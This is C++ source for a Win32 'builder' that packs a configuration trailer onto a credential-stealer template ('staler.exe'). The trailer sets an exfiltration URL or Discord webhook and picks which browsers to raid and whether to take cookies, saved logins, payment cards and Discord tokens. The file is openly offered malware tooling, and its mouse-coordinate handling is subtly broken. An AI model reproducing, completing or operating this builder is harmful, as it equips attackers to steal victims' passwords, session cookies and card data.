// bullX builder — black/red Win32 packer for staler.exe.
// Appends a config trailer to the template:
//   [key:32][flags:u16 LE][endpoint utf8][endpoint_len:u16 LE][magic "BULLXCFG"]
// flags bits 0..3 = cookies/logins/cards/discord tokens, bits 8..13 = chrome/edge/brave/vivaldi/chromium/opera.
// staler.exe reads its own exe at startup and prefers that trailer over defaults.

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00
#endif
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX

#include <windows.h>
#include <shellapi.h>

#include <algorithm>
#include <cstdint>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <cwctype>
#include <filesystem>
#include <optional>
#include <string>
#include <vector>

namespace fs = std::filesystem;

namespace {

constexpr int W = 720;
constexpr int H = 640;
constexpr uint16_t kDefaultFlags = 0x3F0F;

constexpr COLORREF kBlack   = RGB(0, 0, 0);
constexpr COLORREF kRed     = RGB(255, 32, 32);
constexpr COLORREF kRedDim  = RGB(160, 20, 20);
constexpr COLORREF kRedDeep = RGB(72, 8, 8);

constexpr int kBrowserCount = 6;
const wchar_t* const kBrowserNames[kBrowserCount] = {L"CHROME", L"EDGE", L"BRAVE", L"VIVALDI", L"CHROMIUM", L"OPERA"};
const int kBrowserIds[kBrowserCount] = {301, 302, 303, 304, 305, 306};
bool g_browserOn[kBrowserCount] = {true, true, true, true, true, true};

constexpr int kCollectCount = 4;
const wchar_t* const kCollectNames[kCollectCount] = {L"COOKIES", L"LOGINS", L"CARDS", L"DISCORD"};
const int kCollectIds[kCollectCount] = {311, 312, 313, 314};
bool g_collectOn[kCollectCount] = {true, true, true, true};

HINSTANCE g_inst = nullptr;
HWND g_hwnd = nullptr;
HWND g_editKey = nullptr;
HWND g_editEndpoint = nullptr;
HWND g_editOut = nullptr;
HWND g_btn = nullptr;
HBRUSH g_blackBrush = nullptr;

HFONT g_fontTitle = nullptr;
HFONT g_fontSub = nullptr;
HFONT g_fontLabel = nullptr;
HFONT g_fontInput = nullptr;
HFONT g_fontBtn = nullptr;
HFONT g_fontToggle = nullptr;
HFONT g_fontClose = nullptr;
HFONT g_fontLog = nullptr;

std::vector<std::wstring> g_log;

// ---------------------------------------------------------------- text/io

std::wstring trim(std::wstring s) {
    size_t a = 0, b = s.size();
    while (a < b && std::iswspace(s[a])) ++a;
    while (b > a && std::iswspace(s[b - 1])) --b;
    return s.substr(a, b - a);
}

std::string to_utf8(const std::wstring& w) {
    if (w.empty()) return {};
    int n = WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    if (n <= 0) return {};
    std::string s((size_t)n, '\0');
    WideCharToMultiByte(CP_UTF8, 0, w.data(), (int)w.size(), s.data(), n, nullptr, nullptr);
    return s;
}

int hex_val(wchar_t c) {
    if (c >= L'0' && c <= L'9') return (int)(c - L'0');
    if (c >= L'a' && c <= L'f') return (int)(c - L'a') + 10;
    if (c >= L'A' && c <= L'F') return (int)(c - L'A') + 10;
    return -1;
}

std::vector<uint8_t> hex_decode(const std::wstring& s) {
    std::vector<uint8_t> out;
    if (s.size() % 2 != 0) return out;
    for (size_t i = 0; i + 1 < s.size(); i += 2) {
        int hi = hex_val(s[i]), lo = hex_val(s[i + 1]);
        if (hi < 0 || lo < 0) return {};
        out.push_back((uint8_t)((hi << 4) | lo));
    }
    return out;
}

std::optional<std::vector<uint8_t>> read_file_bytes(const std::wstring& path) {
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ,
                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return std::nullopt;
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 0 || sz.QuadPart > (256LL << 20)) {
        CloseHandle(h);
        return std::nullopt;
    }
    std::vector<uint8_t> buf((size_t)sz.QuadPart);
    size_t off = 0;
    while (off < buf.size()) {
        DWORD got = 0;
        DWORD want = (DWORD)std::min<size_t>(buf.size() - off, 1u << 20);
        if (!ReadFile(h, buf.data() + off, want, &got, nullptr) || got == 0) {
            CloseHandle(h);
            return std::nullopt;
        }
        off += got;
    }
    CloseHandle(h);
    return buf;
}

bool write_file_bytes(const fs::path& p, const std::vector<uint8_t>& data) {
    HANDLE h = CreateFileW(p.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD put = 0;
    BOOL ok = WriteFile(h, data.data(), (DWORD)data.size(), &put, nullptr);
    CloseHandle(h);
    return ok && (size_t)put == data.size();
}

fs::path module_dir() {
    wchar_t exe[MAX_PATH]{};
    DWORD n = GetModuleFileNameW(nullptr, exe, MAX_PATH);
    if (n == 0) return fs::current_path();
    return fs::path(exe).parent_path();
}

// ---------------------------------------------------------------- packer

constexpr char kMagic[8] = {'B', 'U', 'L', 'L', 'X', 'C', 'F', 'G'};

void strip_trailer(std::vector<uint8_t>& data) {
    if (data.size() < 44) return;
    if (std::memcmp(data.data() + data.size() - 8, kMagic, 8) != 0) return;
    const size_t ep_len = (size_t)data[data.size() - 10] | ((size_t)data[data.size() - 9] << 8);
    const size_t trailer = 32 + 2 + 2 + ep_len + 8;
    if (data.size() < trailer) return;
    data.resize(data.size() - trailer);
}

bool build_exe(const fs::path& tmpl, const fs::path& out, std::wstring key_hex,
               const std::string& endpoint, uint16_t flags, std::wstring& err) {
    key_hex = trim(key_hex);
    if (key_hex.empty()) key_hex = std::wstring(64, L'0');
    if (key_hex.size() != 64) {
        err = L"key must be 64 hex chars";
        return false;
    }
    std::vector<uint8_t> key = hex_decode(key_hex);
    if (key.size() != 32) {
        err = L"key has non-hex characters";
        return false;
    }
    if (endpoint.size() > 2000) {
        err = L"endpoint too long";
        return false;
    }
    auto data = read_file_bytes(tmpl.wstring());
    if (!data) {
        err = L"template staler.exe not found";
        return false;
    }
    strip_trailer(*data);

    data->insert(data->end(), key.begin(), key.end());
    data->push_back((uint8_t)(flags & 0xFF));
    data->push_back((uint8_t)(flags >> 8));
    data->insert(data->end(), endpoint.begin(), endpoint.end());
    const uint16_t n = (uint16_t)endpoint.size();
    data->push_back((uint8_t)(n & 0xFF));
    data->push_back((uint8_t)(n >> 8));
    data->insert(data->end(), kMagic, kMagic + 8);

    fs::path tmp = out;
    tmp += L".tmp";
    if (!write_file_bytes(tmp, *data)) {
        err = L"cannot write output";
        return false;
    }
    if (!MoveFileExW(tmp.c_str(), out.c_str(), MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH)) {
        std::error_code ec;
        fs::remove(tmp, ec);
        err = L"cannot replace output (is it running?)";
        return false;
    }
    return true;
}

uint16_t flags_from_ui() {
    uint16_t f = 0;
    for (int i = 0; i < kCollectCount; ++i)
        if (g_collectOn[i]) f |= (uint16_t)(1u << i);
    for (int i = 0; i < kBrowserCount; ++i)
        if (g_browserOn[i]) f |= (uint16_t)(1u << (8 + i));
    return f;
}

// ---------------------------------------------------------------- ui helpers

HFONT mkfont(int height, int weight, const wchar_t* face) {
    return CreateFontW(-height, 0, 0, 0, weight, FALSE, FALSE, FALSE, DEFAULT_CHARSET,
                       OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY,
                       DEFAULT_PITCH | FF_SWISS, face);
}

void make_fonts() {
    g_fontTitle  = mkfont(48, FW_HEAVY, L"Segoe UI Black");
    g_fontSub    = mkfont(18, FW_SEMIBOLD, L"Segoe UI");
    g_fontLabel  = mkfont(13, FW_SEMIBOLD, L"Consolas");
    g_fontInput  = mkfont(16, FW_NORMAL, L"Consolas");
    g_fontBtn    = mkfont(22, FW_HEAVY, L"Segoe UI");
    g_fontToggle = mkfont(14, FW_SEMIBOLD, L"Consolas");
    g_fontClose  = mkfont(24, FW_HEAVY, L"Consolas");
    g_fontLog    = mkfont(14, FW_NORMAL, L"Consolas");
}

HWND make_edit(HWND parent, int id, int x, int y, int w, int h, int maxlen) {
    HWND e = CreateWindowExW(0, L"EDIT", L"",
                             WS_CHILD | WS_VISIBLE | ES_LEFT | ES_AUTOHSCROLL,
                             x, y, w, h, parent, (HMENU)(INT_PTR)id, g_inst, nullptr);
    SendMessageW(e, WM_SETFONT, (WPARAM)g_fontInput, TRUE);
    SendMessageW(e, EM_SETLIMITTEXT, (WPARAM)maxlen, 0);
    SendMessageW(e, EM_SETMARGINS, EC_LEFTMARGIN | EC_RIGHTMARGIN, MAKELPARAM(8, 8));
    return e;
}

HWND make_toggle(HWND parent, int id, const wchar_t* label, int x, int y, int w, int h) {
    HWND b = CreateWindowExW(0, L"BUTTON", label,
                             WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
                             x, y, w, h, parent, (HMENU)(INT_PTR)id, g_inst, nullptr);
    SendMessageW(b, WM_SETFONT, (WPARAM)g_fontToggle, TRUE);
    return b;
}

void log_line(const std::wstring& s) {
    g_log.push_back(s);
    if (g_log.size() > 5) g_log.erase(g_log.begin());
}

void paint(HDC dc) {
    RECT rc{0, 0, W, H};
    FillRect(dc, &rc, g_blackBrush);
    SetBkMode(dc, TRANSPARENT);

    // Title block
    HFONT old = (HFONT)SelectObject(dc, g_fontTitle);
    SetTextColor(dc, kRed);
    RECT tr{24, 8, 500, 78};
    DrawTextW(dc, L"bullX", -1, &tr, DT_LEFT | DT_TOP | DT_SINGLELINE);
    SIZE sz{};
    GetTextExtentPoint32W(dc, L"bullX", 5, &sz);
    SelectObject(dc, g_fontSub);
    SetTextColor(dc, kRedDim);
    RECT sr{24 + sz.cx + 14, 34, W - 90, 70};
    DrawTextW(dc, L"builder", -1, &sr, DT_LEFT | DT_TOP | DT_SINGLELINE);

    // Close button
    SelectObject(dc, g_fontClose);
    SetTextColor(dc, kRed);
    RECT cr{W - 58, 18, W - 18, 54};
    DrawTextW(dc, L"X", -1, &cr, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

    // Divider + panels
    HBRUSH deep = CreateSolidBrush(kRedDeep);
    HBRUSH mid = CreateSolidBrush(kRedDim);
    RECT div{24, 86, W - 24, 88};
    FillRect(dc, &div, deep);

    SelectObject(dc, g_fontLabel);
    SetTextColor(dc, kRedDim);
    RECT l1{24, 100, W - 24, 118};
    DrawTextW(dc, L"BUNDLE KEY  /  OPTIONAL  /  64 HEX", -1, &l1, DT_LEFT | DT_TOP | DT_SINGLELINE);
    RECT l2{24, 170, W - 24, 188};
    DrawTextW(dc, L"ENDPOINT  /  URL OR DISCORD WEBHOOK  /  EMPTY = BUNDLE.ZIP BESIDE EXE", -1, &l2, DT_LEFT | DT_TOP | DT_SINGLELINE);
    RECT l3{24, 240, W - 24, 258};
    DrawTextW(dc, L"OUTPUT NAME", -1, &l3, DT_LEFT | DT_TOP | DT_SINGLELINE);
    RECT l4{24, 310, W - 24, 328};
    DrawTextW(dc, L"TARGETS", -1, &l4, DT_LEFT | DT_TOP | DT_SINGLELINE);
    RECT l5{24, 376, W - 24, 394};
    DrawTextW(dc, L"COLLECT", -1, &l5, DT_LEFT | DT_TOP | DT_SINGLELINE);

    RECT b1{24, 124, W - 24, 158};
    FrameRect(dc, &b1, mid);
    RECT b2{24, 194, W - 24, 228};
    FrameRect(dc, &b2, mid);
    RECT b3{24, 264, W - 24, 298};
    FrameRect(dc, &b3, mid);

    SetTextColor(dc, kRedDim);
    RECT hint{244, 466, W - 24, 486};
    DrawTextW(dc, L"staler.exe  ->  output", -1, &hint, DT_LEFT | DT_TOP | DT_SINGLELINE);

    // Log panel
    RECT lf{24, 518, W - 24, H - 16};
    FrameRect(dc, &lf, deep);
    SelectObject(dc, g_fontLog);
    if (g_log.empty()) {
        SetTextColor(dc, kRedDim);
        RECT r{36, 530, W - 40, H - 26};
        DrawTextW(dc, L"ready.", -1, &r, DT_LEFT | DT_TOP | DT_SINGLELINE);
    } else {
        int y = 530;
        for (size_t i = 0; i < g_log.size(); ++i) {
            SetTextColor(dc, (i + 1 == g_log.size()) ? kRed : kRedDim);
            RECT r{36, y, W - 40, y + 20};
            DrawTextW(dc, g_log[i].c_str(), -1, &r,
                      DT_LEFT | DT_TOP | DT_SINGLELINE | DT_PATH_ELLIPSIS);
            y += 18;
        }
    }
    SelectObject(dc, old);
    DeleteObject(mid);
    DeleteObject(deep);
}

void draw_build_button(const DRAWITEMSTRUCT* dis) {
    HDC dc = dis->hDC;
    RECT r = dis->rcItem;
    FillRect(dc, &r, g_blackBrush);
    if (dis->itemState & ODS_SELECTED) {
        HBRUSH rb = CreateSolidBrush(kRed);
        FillRect(dc, &r, rb);
        DeleteObject(rb);
        SetTextColor(dc, kBlack);
    } else {
        HPEN pen = CreatePen(PS_SOLID, 2, kRed);
        HPEN oldPen = (HPEN)SelectObject(dc, pen);
        HBRUSH oldBrush = (HBRUSH)SelectObject(dc, GetStockObject(NULL_BRUSH));
        Rectangle(dc, r.left + 1, r.top + 1, r.right - 1, r.bottom - 1);
        SelectObject(dc, oldPen);
        SelectObject(dc, oldBrush);
        DeleteObject(pen);
        SetTextColor(dc, kRed);
    }
    SetBkMode(dc, TRANSPARENT);
    HFONT oldFont = (HFONT)SelectObject(dc, g_fontBtn);
    RECT t = r;
    DrawTextW(dc, L"BUILD", -1, &t, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
    SelectObject(dc, oldFont);
}

void draw_toggle(const DRAWITEMSTRUCT* dis, bool active) {
    HDC dc = dis->hDC;
    RECT r = dis->rcItem;
    const bool pressed = (dis->itemState & ODS_SELECTED) != 0;
    FillRect(dc, &r, g_blackBrush);
    if (active) {
        HBRUSH rb = CreateSolidBrush(pressed ? kRedDim : kRed);
        FillRect(dc, &r, rb);
        DeleteObject(rb);
        SetTextColor(dc, kBlack);
    } else {
        HBRUSH fb = CreateSolidBrush(pressed ? kRed : kRedDeep);
        RECT fr{r.left, r.top, r.right, r.bottom};
        FrameRect(dc, &fr, fb);
        DeleteObject(fb);
        SetTextColor(dc, pressed ? kRed : kRedDim);
    }
    SetBkMode(dc, TRANSPARENT);
    HFONT oldFont = (HFONT)SelectObject(dc, g_fontToggle);
    wchar_t label[64]{};
    SendMessageW(dis->hwndItem, WM_GETTEXT, 64, (LPARAM)label);
    RECT t = r;
    DrawTextW(dc, label, -1, &t, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
    SelectObject(dc, oldFont);
}

void draw_item(const DRAWITEMSTRUCT* dis) {
    if (dis->CtlID == 201) {
        draw_build_button(dis);
        return;
    }
    for (int i = 0; i < kBrowserCount; ++i) {
        if ((int)dis->CtlID == kBrowserIds[i]) {
            draw_toggle(dis, g_browserOn[i]);
            return;
        }
    }
    for (int i = 0; i < kCollectCount; ++i) {
        if ((int)dis->CtlID == kCollectIds[i]) {
            draw_toggle(dis, g_collectOn[i]);
            return;
        }
    }
}

void do_build() {
    wchar_t key[256]{}, ep[4096]{}, out[512]{};
    SendMessageW(g_editKey, WM_GETTEXT, 256, (LPARAM)key);
    SendMessageW(g_editEndpoint, WM_GETTEXT, 4096, (LPARAM)ep);
    SendMessageW(g_editOut, WM_GETTEXT, 512, (LPARAM)out);

    const fs::path tmpl = module_dir() / L"staler.exe";
    fs::path outp = out[0] ? fs::path(trim(out)) : fs::path(L"staler_out.exe");
    if (outp.is_relative()) outp = module_dir() / outp;

    const uint16_t flags = flags_from_ui();
    int brow = 0, coll = 0;
    for (int i = 0; i < kBrowserCount; ++i) if (g_browserOn[i]) ++brow;
    for (int i = 0; i < kCollectCount; ++i) if (g_collectOn[i]) ++coll;

    std::wstring err;
    if (build_exe(tmpl, outp, key, to_utf8(trim(ep)), flags, err)) {
        log_line(L"built " + outp.wstring());
        log_line(L"targets " + std::to_wstring(brow) + L"/6   collect " + std::to_wstring(coll) + L"/4");
        InvalidateRect(g_hwnd, nullptr, FALSE);
        UpdateWindow(g_hwnd);
        const std::wstring arg = L"/select,\"" + outp.wstring() + L"\"";
        ShellExecuteW(g_hwnd, L"open", L"explorer.exe", arg.c_str(), nullptr, SW_SHOWNORMAL);
    } else {
        log_line(L"fail: " + err);
        InvalidateRect(g_hwnd, nullptr, FALSE);
        UpdateWindow(g_hwnd);
        MessageBoxW(g_hwnd, (L"build failed:\n" + err).c_str(), L"bullX", MB_OK | MB_ICONERROR);
    }
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
        case WM_CREATE: {
            g_hwnd = hwnd;
            g_blackBrush = CreateSolidBrush(kBlack);
            make_fonts();
            g_editKey = make_edit(hwnd, 101, 25, 125, W - 50, 32, 64);
            g_editEndpoint = make_edit(hwnd, 102, 25, 195, W - 50, 32, 2048);
            g_editOut = make_edit(hwnd, 103, 25, 265, W - 50, 32, 256);
            SetWindowTextW(g_editOut, L"staler_out.exe");

            for (int i = 0; i < kBrowserCount; ++i) {
                const int bw = 105;
                make_toggle(hwnd, kBrowserIds[i], kBrowserNames[i], 24 + i * (bw + 8), 332, bw, 30);
            }
            for (int i = 0; i < kCollectCount; ++i) {
                const int cw = 162;
                make_toggle(hwnd, kCollectIds[i], kCollectNames[i], 24 + i * (cw + 8), 398, cw, 30);
            }

            g_btn = CreateWindowExW(0, L"BUTTON", L"BUILD",
                                    WS_CHILD | WS_VISIBLE | BS_OWNERDRAW,
                                    24, 446, 200, 48, hwnd, (HMENU)201, g_inst, nullptr);
            SendMessageW(g_btn, WM_SETFONT, (WPARAM)g_fontBtn, TRUE);
            return 0;
        }
        case WM_CTLCOLOREDIT: {
            HDC dc = (HDC)wParam;
            SetTextColor(dc, kRed);
            SetBkColor(dc, kBlack);
            return (LRESULT)g_blackBrush;
        }
        case WM_ERASEBKGND:
            return 1;
        case WM_PAINT: {
            PAINTSTRUCT ps;
            HDC dc = BeginPaint(hwnd, &ps);
            paint(dc);
            EndPaint(hwnd, &ps);
            return 0;
        }
        case WM_DRAWITEM:
            draw_item((const DRAWITEMSTRUCT*)lParam);
            return TRUE;
        case WM_COMMAND: {
            const int id = LOWORD(wParam);
            if (HIWORD(wParam) == BN_CLICKED) {
                if (id == 201) {
                    do_build();
                    return 0;
                }
                for (int i = 0; i < kBrowserCount; ++i) {
                    if (id == kBrowserIds[i]) {
                        g_browserOn[i] = !g_browserOn[i];
                        InvalidateRect(GetDlgItem(hwnd, id), nullptr, FALSE);
                        return 0;
                    }
                }
                for (int i = 0; i < kCollectCount; ++i) {
                    if (id == kCollectIds[i]) {
                        g_collectOn[i] = !g_collectOn[i];
                        InvalidateRect(GetDlgItem(hwnd, id), nullptr, FALSE);
                        return 0;
                    }
                }
            }
            return 0;
        }
        case WM_LBUTTONDOWN: {
            const int x = (short)LOWORD(lParam);
            const int y = (short)LOWORD(lParam);
            if (x >= W - 60 && x <= W - 12 && y >= 12 && y <= 60) {
                DestroyWindow(hwnd);
                return 0;
            }
            break;
        }
        case WM_NCHITTEST: {
            POINT pt{(short)LOWORD(lParam), (short)LOWORD(lParam)};
            ScreenToClient(hwnd, &pt);
            if (pt.y < 86 && !(pt.x >= W - 60 && pt.x <= W - 12 && pt.y >= 12 && pt.y <= 60))
                return HTCAPTION;
            return HTCLIENT;
        }
        case WM_KEYDOWN:
            if (wParam == VK_ESCAPE) {
                DestroyWindow(hwnd);
                return 0;
            }
            break;
        case WM_DESTROY:
            PostQuitMessage(0);
            return 0;
        default:
            break;
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

} // namespace

int APIENTRY wWinMain(HINSTANCE hInst, HINSTANCE, PWSTR, int nCmdShow) {
    int argc = 0;
    PWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);

    if (argc >= 2 && std::wcscmp(argv[1], L"--build") == 0) {
        bool ok = false;
        if (argc >= 5) {
            fs::path out = argv[4];
            if (out.is_relative()) out = module_dir() / out;
            uint16_t flags = kDefaultFlags;
            if (argc >= 6) flags = (uint16_t)std::wcstoul(argv[5], nullptr, 0);
            std::wstring err;
            ok = build_exe(module_dir() / L"staler.exe", out, argv[2], to_utf8(argv[3]), flags, err);
        }
        if (argv) LocalFree(argv);
        return ok ? 0 : 1;
    }
    if (argv) LocalFree(argv);

    g_inst = hInst;
    SetProcessDPIAware();

    WNDCLASSEXW wc{};
    wc.cbSize = sizeof(wc);
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.hCursor = LoadCursorW(nullptr, IDC_ARROW);
    wc.hbrBackground = nullptr;
    wc.lpszClassName = L"bullXBuilder";
    if (!RegisterClassExW(&wc)) return 1;

    const int sw = GetSystemMetrics(SM_CXSCREEN);
    const int sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hwnd = CreateWindowExW(WS_EX_APPWINDOW, L"bullXBuilder", L"bullX builder",
                                WS_POPUP | WS_VISIBLE, (sw - W) / 2, (sh - H) / 2, W, H,
                                nullptr, nullptr, hInst, nullptr);
    if (!hwnd) return 1;
    ShowWindow(hwnd, nCmdShow);
    UpdateWindow(hwnd);

    MSG msg{};
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
    return (int)msg.wParam;
}
